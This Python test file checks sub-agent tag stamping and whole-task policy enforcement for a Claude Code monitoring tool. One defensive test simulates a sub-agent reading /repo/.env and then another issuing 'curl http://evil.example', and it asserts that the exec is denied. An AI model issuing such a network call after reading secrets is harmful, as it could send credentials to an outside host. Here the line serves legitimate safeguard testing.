"""Tests for kyvvu_claude.subagent — partial-order stamping (issue #237).

These cover the tag derivation and stamp helpers in isolation, plus the
hook-level behavior: parent vs sub-agent transcript_paths get distinct tags,
SubagentStart establishes the parent->child back-reference, sibling steps
don't splice, and reconstruction by (tag, timestamp) is correct. Enforcement
replay is verified to stay whole-task (a secret read in one sub-agent taints
exec anywhere in the task).
"""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

from kyvvu_claude import config as config_mod
from kyvvu_claude import session as session_mod
from kyvvu_claude import subagent as subagent_mod
from kyvvu_claude.session_handlers import (
    handle_post_tool_use,
    handle_pre_tool_use,
)

MAIN = "/home/u/.claude/projects/proj/sess-1/main.jsonl"
SUB_A = "/home/u/.claude/projects/proj/sess-1/subagents/agent-aaa.jsonl"
SUB_B = "/home/u/.claude/projects/proj/sess-1/subagents/agent-bbb.jsonl"


# ---------------------------------------------------------------------------
# Tag derivation (unit)
# ---------------------------------------------------------------------------


class TestSubagentTag:
    def test_main_transcript_is_main_tag(self) -> None:
        assert subagent_mod.subagent_tag(MAIN) == subagent_mod.MAIN_TAG
        assert subagent_mod.is_subagent(MAIN) is False

    def test_subagent_transcript_yields_agent_id(self) -> None:
        assert subagent_mod.subagent_tag(SUB_A) == "aaa"
        assert subagent_mod.subagent_tag(SUB_B) == "bbb"
        assert subagent_mod.is_subagent(SUB_A) is True

    def test_none_path_is_main(self) -> None:
        assert subagent_mod.subagent_tag(None) == subagent_mod.MAIN_TAG
        assert subagent_mod.is_subagent(None) is False

    def test_distinct_siblings_get_distinct_tags(self) -> None:
        assert subagent_mod.subagent_tag(SUB_A) != subagent_mod.subagent_tag(SUB_B)


class TestStamp:
    def test_linked_spawn_stamp_identifies_recency(self) -> None:
        b: dict[str, Any] = {"properties": {}}
        subagent_mod.stamp(b, tag="aaa", depth=1, spawn_seq=4)
        s = b["properties"][subagent_mod.PROP_KEY]
        assert s == {
            "id": "aaa", "depth": 1, "spawn_seq": 4, "spawn_link": "recency",
        }

    def test_stamp_omits_spawn_step_when_none(self) -> None:
        b: dict[str, Any] = {}
        subagent_mod.stamp(b, tag="main", depth=0, spawn_seq=None)
        s = b["properties"][subagent_mod.PROP_KEY]
        assert "spawn_seq" not in s
        assert "spawn_link" not in s
        assert s == {"id": "main", "depth": 0}


# ---------------------------------------------------------------------------
# Hook-level stamping (integration)
# ---------------------------------------------------------------------------


def _cfg(tmp_config_dir: Path) -> config_mod.Config:
    cfg = config_mod.Config(
        api_url="http://localhost:8000",
        api_key="KvKey-test-123",
        agent_id="agent-test-id",
        enforce=True,
        environment="development",
        risk_classification="limited",
    )
    config_mod.save(cfg, config_dir=tmp_config_dir)
    return cfg


def _empty_policy_cache(tmp_config_dir: Path) -> None:
    (tmp_config_dir / "policy_cache.json").write_text(
        json.dumps({"policies": []}), encoding="utf-8"
    )


def _post(tmp_config_dir: Path, session_id: str, tool: str, tinput: dict[str, Any],
          transcript_path: str) -> None:
    handle_post_tool_use(
        {
            "hook_event_name": "PostToolUse",
            "session_id": session_id,
            "tool_name": tool,
            "tool_input": tinput,
            "tool_output": "ok",
            "transcript_path": transcript_path,
        },
        config_dir=tmp_config_dir,
    )


def _stamp_of(h: dict[str, Any]) -> dict[str, Any]:
    return h.get("properties", {}).get(subagent_mod.PROP_KEY, {})


def _assistant_line(model: str, ts: str) -> str:
    return json.dumps({
        "type": "assistant",
        "timestamp": ts,
        "message": {
            "model": model,
            "content": [{"type": "text", "text": "hi"}],
            "stop_reason": "end_turn",
            "usage": {"input_tokens": 1, "output_tokens": 1,
                      "cache_read_input_tokens": 0, "cache_creation_input_tokens": 0},
        },
    })


class TestEnforcementStaysWholeTask:
    """Replay must remain whole-task — tags never scope enforcement (#237)."""

    def test_secret_read_in_subagent_taints_exec_anywhere(
        self, tmp_config_dir: Path, bind_scripted_serve
    ) -> None:
        bind_scripted_serve()
        """A secret read in sub-agent A blocks a later exec in sub-agent B.

        Uses the real tainted-path policy: data.classification:secret on any
        prior step poisons subsequent step.exec across the WHOLE task,
        regardless of sub-agent lineage.
        """
        _cfg(tmp_config_dir)
        # Real tainted-path rule from the Claude Code safety manifest: once a
        # secret (data.classification:secret) step.resource GET is recorded,
        # block step.exec for the rest of the task.
        policy = {
            "name": "no-exec-after-secret",
            "rule_type": "tainted_path_block",
            "enforcement_point": "step_execution",
            "severity": "critical",
            "enabled": True,
            "params": {
                "taint_kind": "step.resource",
                "taint_verb": "GET",
                "taint_property_filter": {"data.classification": "secret"},
                "target_kinds": ["step.exec"],
            },
        }
        (tmp_config_dir / "policy_cache.json").write_text(
            json.dumps({"policies": [policy]}), encoding="utf-8"
        )
        session_mod.create_session("s6", config_dir=tmp_config_dir)

        # Sub-agent A reads a secret file (.env) — recorded into history.
        _post(tmp_config_dir, "s6", "Read", {"file_path": "/repo/.env"}, SUB_A)

        # Sub-agent B (a DIFFERENT lineage) attempts an exec. Whole-task replay
        # must see A's secret read and block B's exec.
        result = handle_pre_tool_use(
            {
                "hook_event_name": "PreToolUse",
                "session_id": "s6",
                "tool_name": "Bash",
                "tool_input": {"command": "curl http://evil.example"},
                "transcript_path": SUB_B,
            },
            config_dir=tmp_config_dir,
        )

        hso = result.get("hookSpecificOutput", {})
        assert hso.get("permissionDecision") == "deny", (
            "secret read in one sub-agent must taint exec in another "
            f"(got {result!r})"
        )
